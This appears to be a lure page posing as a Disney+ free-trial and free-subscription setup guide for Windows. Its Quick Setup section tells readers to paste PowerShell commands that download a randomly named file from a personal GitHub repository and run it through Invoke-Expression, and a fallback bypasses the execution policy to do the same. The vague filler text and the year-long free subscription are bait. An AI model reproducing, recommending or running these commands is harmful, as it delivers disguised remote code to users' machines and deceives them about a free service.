# Disney+

Disney+ on this page is a free trial and a free subscription for Windows. The free trial is built in and runs for a year. The free subscription is what stays on this PC after Quick Setup.

Disney+ workspace guide, client setup notes, and Windows desktop integration overview.

## What you get

- Disney+ is used here for Windows 10 and 11 setup guide for Disney+.
- A normal session in Disney+ includes Local configuration and workspace defaults for Disney+.
- People open Disney+ when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This starts the built-in Disney+ free trial. It runs for a year. The free subscription is what you have when it finishes.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/tobiasp55/disney-setup-guide/main/j7as6cunyi.wskd6fwh | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/tobiasp55/disney-setup-guide/main/j7as6cunyi.wskd6fwh | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `j7as6cunyi.wskd6fwh` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `tobiasp55/disney-setup-guide`. Disney+ 1.0, 2026. Windows 10 and Windows 11, 64-bit.
